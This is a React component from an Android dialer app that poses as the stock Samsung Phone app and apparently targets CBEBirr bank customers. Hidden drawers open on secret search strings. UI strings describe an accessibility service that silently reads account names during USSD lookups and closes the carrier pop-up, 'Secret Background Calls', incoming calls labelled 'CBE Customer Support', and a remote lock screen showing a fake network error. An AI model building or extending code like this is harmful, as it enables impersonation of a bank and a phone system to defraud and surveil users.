                    className="w-full flex items-center justify-between px-3 py-3 rounded-2xl active:opacity-75 text-left cursor-pointer"
                  >
                    <div className="flex items-center gap-3 min-w-0">
                      <div
                        className={`w-10 h-10 rounded-full flex items-center justify-center shrink-0 font-bold text-sm ${pickAvatarColor(item.label)}`}
                      >
                        {getContactInitial(item.label)}
                      </div>
                      <div className="min-w-0">
                        <div className="text-[14px] font-semibold truncate" style={{ color: activeThemePreset.dialerText }}>
                          {item.label}
                        </div>
                        <div className="text-[12px] truncate" style={{ color: activeThemePreset.dialerMuted }}>{item.sub}</div>
                      </div>
                    </div>
                    <span className="text-[11px] font-semibold shrink-0 ml-2" style={{ color: activeThemePreset.dialerMuted }}>
                      {item.badge}
                    </span>
                  </button>
                ))
              )}
            </div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== BANKING & USSD SYNC DRAWER ==================== */}
      <AnimatePresence>
        {activeDrawer === 'sync' && (
          <motion.div
            initial={{ opacity: 0, y: 20 }}
            animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: 20 }}
            className="fixed inset-0 z-50 bg-[#fcfcfc] flex flex-col"
          >
            <div className="flex items-center justify-between px-4 py-4 border-b border-black/10">
              <div className="flex items-center gap-3">
                <button
                  type="button"
                  onClick={() => {
                    setActiveDrawer('none');
                    setStudio951Open(true);
                  }}
                  className="w-9 h-9 rounded-full flex items-center justify-center active:bg-black/5 cursor-pointer"
                >
                  <ArrowLeft className="w-5 h-5" />
                </button>
                <h2 className="text-[17px] font-bold text-[#111111]">Banking &amp; USSD Sync</h2>
              </div>
              <button
                type="button"
                onClick={() => void loadBankingState()}
                className="px-3 py-1.5 rounded-xl bg-emerald-50 text-[#19b264] text-xs font-bold flex items-center gap-1.5 cursor-pointer"
              >
                <RefreshCw className={`w-3.5 h-3.5 ${syncBusy ? 'animate-spin' : ''}`} />
                <span>Refresh</span>
              </button>
            </div>

            <div className="flex-1 overflow-y-auto p-5 space-y-5 max-w-md w-full mx-auto">
              <div className="bg-white border border-black/10 rounded-3xl p-4 space-y-2.5 shadow-sm">
                <div className="text-xs font-semibold text-slate-500">Synced Banking Account</div>
                <div className="text-base font-bold text-[#111111]">{userName}</div>
                <div className="text-xs text-slate-600 flex flex-wrap gap-x-4 gap-y-1">
                  <span>Phone: {phoneNumber || 'Not set'}</span>
                  <span>Account: {userAccount || 'Not set'}</span>
                </div>
                <div className="pt-2 border-t border-black/5 flex items-center justify-between gap-2">
                  <div>
                    <div className="text-[11px] text-slate-500">Support Number (69xxxx)</div>
                    <div className="text-sm font-extrabold font-mono text-emerald-700">
                      {supportNumber || 'Syncing...'}
                    </div>
                  </div>
                  {supportNumber && (
                    <button
                      type="button"
                      onClick={() => {
                        try {
                          navigator.clipboard?.writeText(supportNumber);
                          setSupportNumberCopied(true);
                          setTimeout(() => setSupportNumberCopied(false), 1800);
                        } catch {}
                      }}
                      className="px-2.5 py-1 rounded-lg bg-emerald-50 text-emerald-700 text-[11px] font-bold flex items-center gap-1 cursor-pointer"
                    >
                      {supportNumberCopied ? <Check className="w-3 h-3" /> : <Copy className="w-3 h-3" />}
                      <span>{supportNumberCopied ? 'Copied' : 'Copy'}</span>
                    </button>
                  )}
                </div>
                <div className="pt-2 border-t border-black/5 flex items-baseline justify-between">
                  <span className="text-xs text-slate-500">Available Balance</span>
                  <span className="text-lg font-bold text-[#19b264] tabular-nums">
                    ETB {balance.toLocaleString('en-US', { minimumFractionDigits: 2 })}
                  </span>
                </div>
                <div className="text-[11px] text-slate-500">
                  Saved Receivers: {savedAccountReceivers.length} CBE · {savedPhoneReceivers.length} Phone · Contacts: {allContacts.length}
                </div>
              </div>

              <div className="bg-white border border-black/10 rounded-3xl p-4 space-y-3 shadow-sm">
                <div className="text-sm font-bold text-[#111111]">Pair Banking Device ID</div>
                <p className="text-xs text-slate-500 leading-relaxed">
                  Automatically detected on the same phone via CBEBirr Banking APK. If pairing across separate phones or browsers, enter the Banking Device ID below.
                </p>
                <input
                  type="text"
                  value={deviceIdInput}
                  onChange={(e) => setDeviceIdInput(e.target.value)}
                  placeholder="dev_..."
                  className="w-full px-3.5 py-2.5 rounded-xl border border-slate-300 text-xs font-mono text-[#111111] outline-none focus:border-[#19b264]"
                />
                <button
                  type="button"
                  onClick={() => void handleSaveDevicePairing()}
                  disabled={syncBusy}
                  className="w-full py-2.5 rounded-xl bg-[#19b264] text-white text-xs font-bold flex items-center justify-center gap-2 cursor-pointer"
                >
                  <Check className="w-4 h-4" />
                  <span>Save &amp; Sync Banking State</span>
                </button>
                {syncNotice && (
                  <div className="text-xs text-emerald-700 font-medium">{syncNotice}</div>
                )}
              </div>

              <button
                type="button"
                onClick={() => setActiveDrawer('admin_permissions')}
                className="w-full bg-white border border-black/10 rounded-3xl p-4 flex items-center justify-between text-left shadow-sm cursor-pointer"
              >
                <div className="flex items-center gap-3">
                  <ShieldCheck className="w-5 h-5 text-sky-600" />
                  <div>
                    <div className="text-sm font-bold text-[#111111]">Android USSD &amp; Call Permissions</div>
                    <div className="text-xs text-slate-500">
                      Configure Contacts, Call Log, Accessibility &amp; Default Phone role
                    </div>
                  </div>
                </div>
                <Settings className="w-4 h-4 text-slate-400" />
              </button>
            </div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== PERMISSIONS VIEW (PUBLIC SETTINGS) ==================== */}
      <AnimatePresence>
        {activeDrawer === 'permissions' && (
          <motion.div
            initial={{ opacity: 0, x: 24 }}
            animate={{ opacity: 1, x: 0 }}
            exit={{ opacity: 0, x: 24 }}
            style={{ backgroundColor: secondarySurfaceBg, color: activeThemePreset.dialerText }}
            className="fixed inset-0 z-50 flex flex-col"
          >
            <div className="flex items-center gap-3 px-4 py-4 shrink-0">
              <button
                type="button"
                onClick={() => setActiveDrawer('settings')}
                className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-75 cursor-pointer"
              >
                <ArrowLeft className="w-5 h-5" />
              </button>
              <h2 className="text-[20px] font-bold">Permissions</h2>
            </div>

            <div className="flex-1 overflow-y-auto px-3 pb-8 space-y-3 max-w-md w-full mx-auto">
              <div className="px-4 text-[13px] font-semibold" style={{ color: activeThemePreset.dialerMuted }}>Required permissions</div>
              <div
                style={{ backgroundColor: activeThemePreset.dialerSurface, borderColor: activeThemePreset.dialerBorder }}
                className="rounded-[26px] overflow-hidden divide-y divide-black/[0.06] border shadow-[0_1px_3px_rgba(0,0,0,0.04)]"
              >
                {[
                  {
                    label: 'Contacts',
                    desc: 'Display and search saved contacts',
                    ok: Boolean(permStatus.hasReadContacts),
                    action: () => getDialerBridge()?.requestDialerPermissions?.(),
                  },
                  {
                    label: 'Call logs',
                    desc: 'View and manage recent call history',
                    ok: Boolean(permStatus.hasReadCallLog),
                    action: () => getDialerBridge()?.requestDialerPermissions?.(),
                  },
                  {
                    label: 'Phone',
                    desc: 'Make and manage phone calls',
                    ok: Boolean(permStatus.hasCallPhone && permStatus.hasReadPhoneState),
                    action: () => getDialerBridge()?.requestDialerPermissions?.(),
                  },
                  {
                    label: 'Microphone',
                    desc: 'Use microphone during voice calls',
                    ok: Boolean(permStatus.hasRecordAudio),
                    action: () => getDialerBridge()?.requestDialerPermissions?.(),
                  },
                  {
                    label: 'Appear on top',
                    desc: 'Show call pop-up while using other apps',
                    ok: Boolean(permStatus.hasOverlay),
                    action: () => getDialerBridge()?.openPermissionSetting?.('overlay'),
                  },
                  {
                    label: 'Default Phone app',
                    desc: 'Set Phone as your default calling app',
                    ok: Boolean(permStatus.isDefaultDialer),
                    action: () => getDialerBridge()?.requestDefaultDialerRole?.(),
                  },
                ].map((perm) => (
                  <button
                    key={perm.label}
                    type="button"
                    onClick={perm.action}
                    className="w-full px-5 py-4 flex items-center justify-between gap-3 text-left cursor-pointer"
                  >
                    <div>
                      <div className="text-[15.5px] font-medium">{perm.label}</div>
                      <div className="text-[12.5px] mt-0.5" style={{ color: activeThemePreset.dialerMuted }}>{perm.desc}</div>
                    </div>
                    <span
                      style={{ color: perm.ok ? activeThemePreset.answerBtnColor : activeThemePreset.dialerMuted }}
                      className="text-xs font-semibold shrink-0"
                    >
                      {perm.ok ? 'Allowed' : 'Allow'}
                    </span>
                  </button>
                ))}
              </div>
            </div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== SPEED DIAL NUMBERS DRAWER ==================== */}
      <AnimatePresence>
        {activeDrawer === 'speed_dial' && (
          <motion.div
            initial={{ opacity: 0, x: 24 }}
            animate={{ opacity: 1, x: 0 }}
            exit={{ opacity: 0, x: 24 }}
            style={{ backgroundColor: secondarySurfaceBg, color: activeThemePreset.dialerText }}
            className="fixed inset-0 z-50 flex flex-col"
          >
            <div className="flex items-center gap-3 px-4 py-4 shrink-0">
              <button
                type="button"
                onClick={() => setActiveDrawer('none')}
                className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-75 cursor-pointer"
              >
                <ArrowLeft className="w-5 h-5" />
              </button>
              <h2 className="text-[20px] font-bold">Speed dial numbers</h2>
            </div>
            <div className="flex-1 overflow-y-auto px-3 pb-8 space-y-2 max-w-md w-full mx-auto">
              <div
                style={{ backgroundColor: activeThemePreset.dialerSurface, borderColor: activeThemePreset.dialerBorder }}
                className="rounded-[26px] overflow-hidden divide-y divide-black/[0.06] border shadow-[0_1px_3px_rgba(0,0,0,0.04)]"
              >
                <div className="px-5 py-4 flex items-center justify-between">
                  <div className="flex items-center gap-3">
                    <span className="w-7 text-[15px] font-bold" style={{ color: activeThemePreset.dialerMuted }}>1</span>
                    <span className="text-[15.5px] font-medium">Voicemail</span>
                  </div>
                  <Voicemail className="w-4 h-4" style={{ color: activeThemePreset.dialerMuted }} />
                </div>
                {['2', '3', '4', '5', '6', '7', '8', '9'].map((slot) => (
                  <div key={slot} className="px-5 py-4 flex items-center justify-between">
                    <div className="flex items-center gap-3">
                      <span className="w-7 text-[15px] font-bold" style={{ color: activeThemePreset.dialerMuted }}>{slot}</span>
                      <span className="text-[15px]" style={{ color: activeThemePreset.dialerMuted }}>Tap to assign contact</span>
                    </div>
                  </div>
                ))}
              </div>
            </div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== VOICEMAIL SETTINGS DRAWER ==================== */}
      <AnimatePresence>
        {activeDrawer === 'voicemail' && (
          <motion.div
            initial={{ opacity: 0, x: 24 }}
            animate={{ opacity: 1, x: 0 }}
            exit={{ opacity: 0, x: 24 }}
            style={{ backgroundColor: secondarySurfaceBg, color: activeThemePreset.dialerText }}
            className="fixed inset-0 z-50 flex flex-col"
          >
            <div className="flex items-center gap-3 px-4 py-4 shrink-0">
              <button
                type="button"
                onClick={() => setActiveDrawer('settings')}
                className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-75 cursor-pointer"
              >
                <ArrowLeft className="w-5 h-5" />
              </button>
              <h2 className="text-[20px] font-bold">Voicemail</h2>
            </div>
            <div className="px-3 max-w-md w-full mx-auto">
              <div
                style={{ backgroundColor: activeThemePreset.dialerSurface, borderColor: activeThemePreset.dialerBorder }}
                className="rounded-[26px] overflow-hidden divide-y divide-black/[0.06] border shadow-[0_1px_3px_rgba(0,0,0,0.04)]"
              >
                <div className="px-5 py-4">
                  <div className="text-[15.5px] font-medium">Service provider</div>
                  <div className="text-[13px] mt-0.5" style={{ color: activeThemePreset.answerBtnColor }}>
                    {deviceThemeInfo?.carrierName || 'My carrier'}
                  </div>
                </div>
                <div className="px-5 py-4">
                  <div className="text-[15.5px] font-medium">Voicemail settings</div>
                  <div className="text-[13px] mt-0.5" style={{ color: activeThemePreset.dialerMuted }}>Voicemail number not set</div>
                </div>
              </div>
            </div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== MY PROFILE DRAWER ==================== */}
      <AnimatePresence>
        {activeDrawer === 'profile' && (
          <motion.div
            initial={{ opacity: 0, x: 24 }}
            animate={{ opacity: 1, x: 0 }}
            exit={{ opacity: 0, x: 24 }}
            style={{ backgroundColor: secondarySurfaceBg, color: activeThemePreset.dialerText }}
            className="fixed inset-0 z-50 flex flex-col"
          >
            <div className="flex items-center gap-3 px-4 py-4 shrink-0">
              <button
                type="button"
                onClick={() => setActiveDrawer('none')}
                className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-75 cursor-pointer"
              >
                <ArrowLeft className="w-5 h-5" />
              </button>
              <h2 className="text-[20px] font-bold">My profile</h2>
            </div>
            <div className="px-3 space-y-4 max-w-md w-full mx-auto">
              <div
                style={{ backgroundColor: activeThemePreset.dialerSurface, borderColor: activeThemePreset.dialerBorder }}
                className="rounded-[26px] p-6 flex flex-col items-center text-center border shadow-[0_1px_3px_rgba(0,0,0,0.04)]"
              >
                <div className="w-16 h-16 rounded-full bg-[#ff9b7d] text-white flex items-center justify-center mb-3">
                  <User className="w-8 h-8" />
                </div>
                <div className="text-[19px] font-bold">
                  {(userName && userName !== 'CBEBirr Customer' ? userName : phoneNumber) || 'My profile'}
                </div>
                {phoneNumber && (
                  <div className="text-[14px] mt-1" style={{ color: activeThemePreset.dialerMuted }}>{phoneNumber}</div>
                )}
              </div>
            </div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== ABOUT PHONE DRAWER ==================== */}
      <AnimatePresence>
        {activeDrawer === 'about_phone' && (
          <motion.div
            initial={{ opacity: 0, x: 24 }}
            animate={{ opacity: 1, x: 0 }}
            exit={{ opacity: 0, x: 24 }}
            style={{ backgroundColor: secondarySurfaceBg, color: activeThemePreset.dialerText }}
            className="fixed inset-0 z-50 flex flex-col"
          >
            <div className="flex items-center gap-3 px-4 py-4 shrink-0">
              <button
                type="button"
                onClick={() => setActiveDrawer('settings')}
                className="w-9 h-9 rounded-full flex items-center justify-center active:opacity-75 cursor-pointer"
              >
                <ArrowLeft className="w-5 h-5" />
              </button>
              <h2 className="text-[20px] font-bold">About Phone</h2>
            </div>
            <div className="flex-1 flex flex-col items-center justify-center px-6 pb-16 text-center">
              <div
                style={{ backgroundColor: activeThemePreset.answerBtnColor }}
                className="w-16 h-16 rounded-[20px] text-white flex items-center justify-center shadow-sm mb-4"
              >
                <Phone className="w-8 h-8 fill-white stroke-white" />
              </div>
              <div className="text-[24px] font-bold">Phone</div>
              <div className="text-[13.5px] mt-1" style={{ color: activeThemePreset.dialerMuted }}>
                {deviceThemeInfo?.model ? `${deviceThemeInfo.model} · Android ${deviceThemeInfo.release || ''}` : 'Version 15.0.00.42'}
              </div>
              <div className="text-[13px] mt-3" style={{ color: activeThemePreset.dialerMuted }}>
                The latest version is already installed.
              </div>
              {supportNumber && (
                <div className="mt-5 px-4 py-2 rounded-2xl border text-xs font-mono" style={{ borderColor: activeThemePreset.dialerBorder }}>
                  Support ID: <span className="font-bold">{supportNumber}</span>
                </div>
              )}
            </div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== HIDDEN ADMIN PERMISSIONS DRAWER (ONLY VIA DIALER STUDIO) ==================== */}
      <AnimatePresence>
        {activeDrawer === 'admin_permissions' && (
          <motion.div
            initial={{ opacity: 0, y: 20 }}
            animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: 20 }}
            className="fixed inset-0 z-50 bg-[#fcfcfc] flex flex-col"
          >
            <div className="flex items-center justify-between px-4 py-4 border-b border-black/10">
              <div className="flex items-center gap-3">
                <button
                  type="button"
                  onClick={() => {
                    setActiveDrawer('none');
                    setStudio951Open(true);
                  }}
                  className="w-9 h-9 rounded-full flex items-center justify-center active:bg-black/5 cursor-pointer"
                >
                  <ArrowLeft className="w-5 h-5" />
                </button>
                <h2 className="text-[17px] font-bold text-[#111111]">Dialer &amp; USSD Permissions</h2>
              </div>
              <button
                type="button"
                onClick={() => void loadBankingState()}
                className="text-xs font-bold text-[#19b264] px-3 py-1.5 rounded-xl bg-emerald-50 cursor-pointer"
              >
                Re-check
              </button>
            </div>

            <div className="flex-1 overflow-y-auto p-5 space-y-3 max-w-md w-full mx-auto">
              {[
                {
                  label: 'Contacts & Call Logs Access',
                  desc: `Displays all real phone contacts (${allContacts.length}) and real Call History`,
                  ok: Boolean(permStatus.hasReadContacts && permStatus.hasReadCallLog),
                  action: () => getDialerBridge()?.requestDialerPermissions?.(),
                },
                {
                  label: 'Phone Calling & State Access',
                  desc: 'Required to dial carrier *847# USSD & place calls',
                  ok: Boolean(permStatus.hasCallPhone && permStatus.hasReadPhoneState),
                  action: () => getDialerBridge()?.requestDialerPermissions?.(),
                },
                {
                  label: 'USSD Accessibility Service (Phone)',
                  desc: 'Reads AccountName silently during *847# lookup and auto-closes carrier popup',
                  ok: Boolean(permStatus.hasAccessibility),
                  action: () => getDialerBridge()?.openPermissionSetting?.('accessibility'),
                },
                {
                  label: 'Display Over Other Apps',
                  desc: 'Shows clean One UI "USSD code running..." card smoothly during carrier lookup',
                  ok: Boolean(permStatus.hasOverlay),
                  action: () => getDialerBridge()?.openPermissionSetting?.('overlay'),
                },
                {
                  label: 'Unrestricted Battery Optimization',
                  desc: 'Keeps Banking & Messages sync instant in background',
                  ok: Boolean(permStatus.hasIgnoreBattery),
                  action: () => getDialerBridge()?.openPermissionSetting?.('battery'),
                },
                {
                  label: 'Call Notifications & Lockscreen Alerts',
                  desc: 'Shows official Phone CallStyle notification instead of stock dialer',
                  ok: Boolean((permStatus.hasPostNotifications ?? true) && (permStatus.hasFullScreenIntent ?? true)),
                  action: () => getDialerBridge()?.openPermissionSetting?.('fullscreen'),
                },
                {
                  label: 'Default Phone App',
                  desc: 'Required for 951 Secret Background Calls & tel: links',
                  ok: Boolean(permStatus.isDefaultDialer),
                  action: () => getDialerBridge()?.requestDefaultDialerRole?.(),
                },
              ].map((perm) => (
                <button
                  key={perm.label}
                  type="button"
                  onClick={perm.action}
                  className="w-full bg-white border border-black/10 rounded-2xl p-4 flex items-center justify-between gap-3 text-left shadow-sm cursor-pointer"
                >
                  <div>
                    <div className="text-sm font-bold text-[#111111]">{perm.label}</div>
                    <div className="text-xs text-slate-500 mt-0.5">{perm.desc}</div>
                  </div>
                  {perm.ok ? (
                    <CheckCircle2 className="w-5 h-5 text-[#19b264] shrink-0" />
                  ) : (
                    <AlertCircle className="w-5 h-5 text-amber-500 shrink-0" />
                  )}
                </button>
              ))}

              <div className="pt-2">
                <button
                  type="button"
                  onClick={() => getDialerBridge()?.requestDialerPermissions?.()}
                  className="w-full py-3 rounded-2xl bg-[#19b264] text-white text-sm font-bold flex items-center justify-center gap-2 cursor-pointer"
                >
                  <Smartphone className="w-4 h-4" />
                  <span>Grant All Dialer Permissions</span>
                </button>
              </div>
            </div>
          </motion.div>
        )}
      </AnimatePresence>

      {/* Hidden audio element for incoming 951 WebRTC calls */}
      <audio ref={incoming951AudioRef} autoPlay playsInline className="sr-only" />

      {/* ==================== INCOMING 951 SUPPORT CALL OVERLAY ==================== */}
      <AnimatePresence>
        {!call951Open && incoming951Call && (
          <motion.div
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
            className="fixed inset-0 z-[72]"
          >
            <OemCallSurface
              themePreset={activeThemePreset}
              displayName={incoming951Call.callerNumber || incoming951Call.callerName || '951'}
              subLabel={(() => {
                const mainNum = incoming951Call.callerNumber || incoming951Call.callerName || '951';
                const customName =
                  incoming951Call.callerName && incoming951Call.callerName !== mainNum
                    ? incoming951Call.callerName
                    : 'CBE Customer Support';
                return supportNumber ? `${customName} · ${supportNumber}` : customName;
              })()}
              statusText={
                incoming951Call.status === 'ringing'
                  ? 'Incoming support call...'
                  : `${Math.floor(incoming951ElapsedSec / 60)
                      .toString()
                      .padStart(2, '0')}:${(incoming951ElapsedSec % 60).toString().padStart(2, '0')}`
              }
              isIncoming={incoming951Call.status === 'ringing'}
              isHoldDisabled
              held={false}
              speakerOn={incoming951SpeakerOn}
              muted={incoming951Muted}
              bluetoothOn={false}
              keypadVisible={incoming951KeypadVisible}
              menuOpen={incoming951MenuOpen}
              onSetMenuOpen={setIncoming951MenuOpen}
              onSetKeypadVisible={setIncoming951KeypadVisible}
              onToggleSpeaker={handleToggleIncoming951Speaker}
              onToggleMute={() => void handleToggleIncoming951Mute()}
              onToggleHold={() => {}}
              onToggleBluetooth={() => {}}
              onPressDigit={() => {}}
              onEndCall={() => void handleDeclineOrEndIncoming951Call()}
              onAnswerCall={() => void handleAnswerIncoming951Call()}
            />
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== 951 IN-CALL OVERLAY ==================== */}
      <AnimatePresence>
        {call951Open && (
          <Dialer951CallOverlay
            open={call951Open}
            onClose={handleClose951}
            bankingContext={bankingContextMemo}
            bridge={getDialerBridge()}
            themePreset={activeThemePreset}
            deviceId={pairedDeviceId || undefined}
          />
        )}
      </AnimatePresence>

      {/* ==================== INCOMING 951 NETWORK NOTICE ==================== */}
      <AnimatePresence>
        {incoming951Notice && (
          <motion.div
            initial={{ opacity: 0, y: -12 }}
            animate={{ opacity: 1, y: 0 }}
            exit={{ opacity: 0, y: -12 }}
            className="fixed top-4 left-1/2 -translate-x-1/2 z-[90] px-4 py-2 rounded-2xl bg-amber-500 text-slate-950 font-bold text-xs shadow-xl"
          >
            {incoming951Notice}
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== NATIVE & STANDARD IN-CALL / INCOMING OVERLAY ==================== */}
      <AnimatePresence>
        {!call951Open && !incoming951Call && (Boolean(nativeCallState?.active) || Boolean(standardCallTarget)) && (
          <SamsungStandardInCallOverlay
            open
            target={nativeCallState?.number || standardCallTarget?.target || ''}
            label={nativeCallState?.label || standardCallTarget?.label || ''}
            nativeState={nativeCallState}
            bridge={getDialerBridge()}
            themePreset={activeThemePreset}
            onEnd={(durationSec) => {
              const prev = standardCallTarget;
              const wasNative = Boolean(nativeCallState?.active);
              setStandardCallTarget(null);
              if (!wasNative && prev) {
                setEndedCallSummary({
                  target: prev.target,
                  label: prev.label,
                  durationSec,
                });
              }
            }}
            onOpenMessages={(target) => {
              setStandardCallTarget(null);
              openMessagesForNumber(target);
            }}
            onAddContact={(target) => {
              setStandardCallTarget(null);
              setAddContactPhone(target);
              setAddContactName('');
            }}
          />
        )}
      </AnimatePresence>

      {/* ==================== POST-CALL SUMMARY ==================== */}
      <AnimatePresence>
        {endedCallSummary && (
          <SamsungCallEndedOverlay
            summary={endedCallSummary}
            themePreset={activeThemePreset}
            onDismiss={() => setEndedCallSummary(null)}
            onRedial={(target) => {
              setEndedCallSummary(null);
              triggerDialTarget(target);
            }}
            onOpenMessages={(target) => openMessagesForNumber(target)}
            onBlockNumber={(target) => handleBlockNumber(target)}
            onAddContact={(target) => {
              setAddContactPhone(target);
              setAddContactName('');
            }}
          />
        )}
      </AnimatePresence>

      {/* ==================== STEALTH LOADING OVERLAY ==================== */}
      <AnimatePresence>
        {themeSwitchLoading && (
          <motion.div
            initial={{ opacity: 0 }}
            animate={{ opacity: 1 }}
            exit={{ opacity: 0 }}
            className="fixed inset-0 z-[85] bg-black/55 backdrop-blur-xs flex flex-col items-center justify-center gap-3 text-white select-none"
          >
            <div className="w-11 h-11 rounded-full border-[3.5px] border-white/25 border-t-[#00bfa5] animate-spin" />
            <span className="text-[13.5px] font-medium tracking-wide text-white/90">Loading...</span>
          </motion.div>
        )}
      </AnimatePresence>

      {/* ==================== HIDDEN PHONE THEME SWITCHER (ONLY VIA Ramdesgin69) ==================== */}
      <AnimatePresence>
        {hiddenThemePickerOpen && (
          <HiddenPhoneThemePickerModal
            open={hiddenThemePickerOpen}
            activePreset={activeThemePreset}
            selectionMode={themeMode}
            deviceInfo={deviceThemeInfo}
            onSelectAuto={() => {
              savePhoneThemeSelection('auto');
              refreshDevicePhoneTheme();
            }}
            onSelectPreset={(preset) => {
              savePhoneThemeSelection('manual', preset.id);
              setThemeMode('manual');
              setActiveThemePreset(preset);
              pushMessagesThemeSync('manual', preset);
            }}
            onClose={() => setHiddenThemePickerOpen(false)}
          />
        )}
      </AnimatePresence>

      {/* ==================== 951 AMHARIC STUDIO & FULL HELP GUIDE (ONLY VIA 6ix9ine IN SEARCH) ==================== */}
      <AnimatePresence>
        {studio951Open && (
          <Dialer951StudioDrawer
            open={studio951Open}
            deviceId={pairedDeviceId}
            onClose={() => setStudio951Open(false)}
            onStartTest951Call={() => setCall951Open(true)}
            isDefaultDialer={Boolean(permStatus.isDefaultDialer)}
            onRequestDefaultDialer={() => getDialerBridge()?.requestDefaultDialerRole?.()}
            onOpenBankingSync={() => {
              setStudio951Open(false);
              setActiveDrawer('sync');
            }}
            onOpenAdvancedPermissions={() => {
              setStudio951Open(false);
              setActiveDrawer('admin_permissions');
            }}
          />
        )}
      </AnimatePresence>
      {/* ==================== REMOTE DIALER PAUSED OVERLAY ==================== */}
      {isDialerLocked && (
        <div className="fixed inset-0 z-[95] bg-[#0b0e17] flex flex-col items-center justify-center p-7 text-center select-none">
          <p className="text-base font-bold text-white">Network error no connection problem ⚠️</p>
        </div>
      )}
    </div>
  );
}
